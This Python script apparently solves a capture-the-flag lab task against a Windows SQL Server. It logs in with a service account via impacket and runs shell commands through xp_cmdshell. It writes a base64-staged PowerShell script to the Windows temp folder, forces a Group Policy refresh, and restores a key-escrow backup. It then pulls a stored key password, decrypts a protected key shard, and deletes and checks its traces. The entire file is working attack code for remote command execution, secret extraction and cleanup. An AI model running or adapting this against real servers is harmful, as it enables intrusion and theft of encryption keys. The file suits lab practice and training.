#!/usr/bin/env python3
# Fuente y referencia: RenatoCDM - https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/d4f59f33b532da70f326b6af90a19226e2f4949d/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-10-the-scaling-of-mt-ransummit.md?plain=1#L4
"""Stage the scoped SQ10 task and recover SQL shard 3 through the lab TDS route.

Run with proxychains when SUMMIT-SQL is only reachable through the SUMMIT-DC
bridge. Credentials and shard output remain in private files outside Git.
"""

import argparse
import base64
import hashlib
import os
from pathlib import Path

from impacket.tds import MSSQL


def query(sql: MSSQL, statement: str):
    rows = sql.sql_query(statement)
    if sql.lastError:
        raise RuntimeError("TDS query failed")
    return rows


def quote_sql(value: str) -> str:
    return value.replace("'", "''")


def run_cmd(sql: MSSQL, command: str):
    return query(sql, "EXEC master.sys.xp_cmdshell N'" + quote_sql(command) + "'")


def stage(sql: MSSQL, source: Path) -> None:
    payload = source.read_bytes()
    encoded = base64.b64encode(payload).decode("ascii")
    if len(encoded) > 6000:
        raise SystemExit("Task script exceeds the single-command staging limit")
    digest = hashlib.sha256(payload).hexdigest()
    destination = r"C:\Windows\Temp\SQ10-Escrow-OneTime.ps1"
    powershell = (
        "[IO.File]::WriteAllBytes('" + destination + "',"
        "[Convert]::FromBase64String('" + encoded + "'));"
        "Write-Output 'SQ10_SCRIPT_STAGED'"
    )
    command = 'powershell.exe -NoProfile -Command "' + powershell + '"'
    run_cmd(sql, command)
    rows = run_cmd(sql, "certutil -hashfile " + destination + " SHA256")
    actual = "".join(str(row.get("output") or "") for row in rows).lower().replace(" ", "")
    if digest not in actual:
        raise RuntimeError("staged script checksum differs")
    print("TASK_SCRIPT_STAGED_AND_HASH_VERIFIED")


def refresh(sql: MSSQL) -> None:
    rows = run_cmd(sql, "gpupdate /target:computer /force /wait:25")
    for row in rows[:35]:
        value = row.get("output")
        if value:
            print(value)


def status(sql: MSSQL) -> None:
    rows = run_cmd(sql, r"type C:\Windows\Temp\sq10_escrow_status.txt")
    for row in rows:
        value = row.get("output")
        if value:
            print(value)


def data_dir(sql: MSSQL) -> None:
    rows = query(
        sql,
        "SELECT CAST(SERVERPROPERTY('InstanceDefaultDataPath') AS nvarchar(4000)) AS path",
    )
    if len(rows) != 1 or not rows[0].get("path"):
        raise SystemExit("SQL instance default data path unavailable")
    value = rows[0]["path"]
    if isinstance(value, bytes):
        value = value.decode("utf-16le")
    print(value)


def restore(sql: MSSQL, data_dir: str) -> None:
    backup = r"C:\Windows\Temp\sq10_keyescrow_copy.bak"
    existing = query(sql, "SELECT name FROM sys.databases WHERE name=N'SQ10_KeyEscrow_Temp'")
    if existing:
        raise SystemExit("temporary restore database already exists")
    files = query(sql, "RESTORE FILELISTONLY FROM DISK=N'" + quote_sql(backup) + "'")
    logical = {
        row["LogicalName"].decode("utf-8")
        if isinstance(row.get("LogicalName"), bytes)
        else str(row.get("LogicalName"))
        for row in files
    }
    if logical != {"KeyEscrow", "KeyEscrow_log"}:
        raise SystemExit("unexpected backup logical files")
    root = data_dir.rstrip("\\/")
    data = root + r"\SQ10_KeyEscrow_Temp.mdf"
    log = root + r"\SQ10_KeyEscrow_Temp_log.ldf"
    statement = (
        "RESTORE DATABASE [SQ10_KeyEscrow_Temp] FROM DISK=N'" + quote_sql(backup) + "' WITH "
        "MOVE N'KeyEscrow' TO N'" + quote_sql(data) + "', "
        "MOVE N'KeyEscrow_log' TO N'" + quote_sql(log) + "', RECOVERY"
    )
    query(sql, statement)
    print("TEMP_ESCROW_DATABASE_RESTORED")


def decrypt(sql: MSSQL, output: Path) -> None:
    rows = query(
        sql,
        "SELECT name,kek FROM SQ10_KeyEscrow_Temp.dbo.CustodyKEK "
        "WHERE name=N'SummitShardKey'",
    )
    if len(rows) != 1:
        raise SystemExit("expected exactly one SummitShardKey escrow row")
    kek = rows[0]["kek"]
    if isinstance(kek, bytes):
        kek = kek.decode("utf-8")
    if not isinstance(kek, str) or not kek:
        raise SystemExit("unexpected KEK representation")
    query(
        sql,
        "OPEN SYMMETRIC KEY SummitShardKey DECRYPTION BY PASSWORD = '"
        + quote_sql(kek) + "'",
    )
    try:
        rows = query(
            sql, "SELECT DECRYPTBYKEY(Payload) AS plain "
            "FROM ShardDB.dbo.KeyShards WHERE ShardId=3"
        )
        if len(rows) != 1 or not isinstance(rows[0].get("plain"), bytes):
            raise SystemExit("SQL shard 3 was not decrypted")
        raw = rows[0]["plain"]
        if len(raw) != 128:
            raise SystemExit("unexpected decrypted payload length")
        shard_text = bytes.fromhex(raw.decode("ascii")).decode("utf-16le")
        shard = bytes.fromhex(shard_text)
        if len(shard) != 16:
            raise SystemExit("SQL shard 3 is not 16 bytes")
        os.umask(0o077)
        output.write_text(shard.hex() + "\n", encoding="ascii")
        output.chmod(0o600)
        print("SQL_SHARD3_WRITTEN", output, "BYTES", len(shard))
    finally:
        query(sql, "CLOSE SYMMETRIC KEY SummitShardKey")


def cleanup_db(sql: MSSQL) -> None:
    existing = query(sql, "SELECT name FROM sys.databases WHERE name=N'SQ10_KeyEscrow_Temp'")
    if existing:
        query(sql, "ALTER DATABASE [SQ10_KeyEscrow_Temp] SET SINGLE_USER WITH ROLLBACK IMMEDIATE")
        query(sql, "DROP DATABASE [SQ10_KeyEscrow_Temp]")
    query(sql, "DROP TABLE IF EXISTS tempdb.dbo.SQ10ToolTransfer")
    print("TEMP_SQL_DATABASE_AND_TABLE_REMOVED")


def verify_clean(sql: MSSQL) -> None:
    db_absent = not query(
        sql, "SELECT name FROM sys.databases WHERE name=N'SQ10_KeyEscrow_Temp'"
    )
    rows = query(
        sql,
        "SELECT CASE WHEN OBJECT_ID(N'tempdb.dbo.SQ10ToolTransfer') IS NULL "
        "THEN 0 ELSE 1 END AS present",
    )
    table_absent = len(rows) == 1 and int(rows[0]["present"]) == 0
    names = (
        "sq10_keyescrow_copy.bak",
        "sq10_escrow_status.txt",
        "SQ10-Escrow-OneTime.ps1",
    )
    files_absent = True
    for name in names:
        path = "C:\\Windows\\Temp\\" + name
        rows = query(sql, "EXEC master.sys.xp_fileexist N'" + quote_sql(path) + "'")
        absent = len(rows) == 1 and int(rows[0].get("File Exists") or 0) == 0
        print("FILE_ABSENT", name, absent)
        files_absent = files_absent and absent
    print("TEMP_DB_ABSENT", db_absent)
    print("TRANSFER_TABLE_ABSENT", table_absent)
    if not (db_absent and table_absent and files_absent):
        raise SystemExit("SQ10 cleanup incomplete; inspect lab artifacts")
    print("SQ10_SQL_CLEAN_VERIFIED")


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--sql-host", required=True)
    parser.add_argument("--sql-name", required=True)
    parser.add_argument("--domain", default="RANSOMMIT")
    parser.add_argument("--user", default="svc_sqlsummit")
    parser.add_argument("--password-file", required=True, type=Path)
    parser.add_argument("--port", type=int, default=1433)
    action = parser.add_subparsers(dest="action", required=True)
    stage_parser = action.add_parser("stage")
    stage_parser.add_argument("--script-file", required=True, type=Path)
    action.add_parser("refresh")
    action.add_parser("status")
    action.add_parser("data-dir")
    restore_parser = action.add_parser("restore")
    restore_parser.add_argument("--data-dir", required=True)
    decrypt_parser = action.add_parser("decrypt")
    decrypt_parser.add_argument("--output", required=True, type=Path)
    action.add_parser("cleanup-db")
    action.add_parser("verify-clean")
    args = parser.parse_args()

    password = args.password_file.read_text(encoding="utf-8").strip()
    sql = MSSQL(args.sql_host, args.port, remoteName=args.sql_name)
    sql.connect()
    try:
        database = "ShardDB" if args.action == "decrypt" else "master"
        if not sql.login(database, args.user, password, domain=args.domain,
                         useWindowsAuth=True):
            raise SystemExit("SQL login failed")
        if args.action == "stage":
            stage(sql, args.script_file)
        elif args.action == "refresh":
            refresh(sql)
        elif args.action == "status":
            status(sql)
        elif args.action == "data-dir":
            data_dir(sql)
        elif args.action == "restore":
            restore(sql, args.data_dir)
        elif args.action == "decrypt":
            decrypt(sql, args.output)
        elif args.action == "cleanup-db":
            cleanup_db(sql)
        elif args.action == "verify-clean":
            verify_clean(sql)
    finally:
        sql.disconnect()


if __name__ == "__main__":
    main()
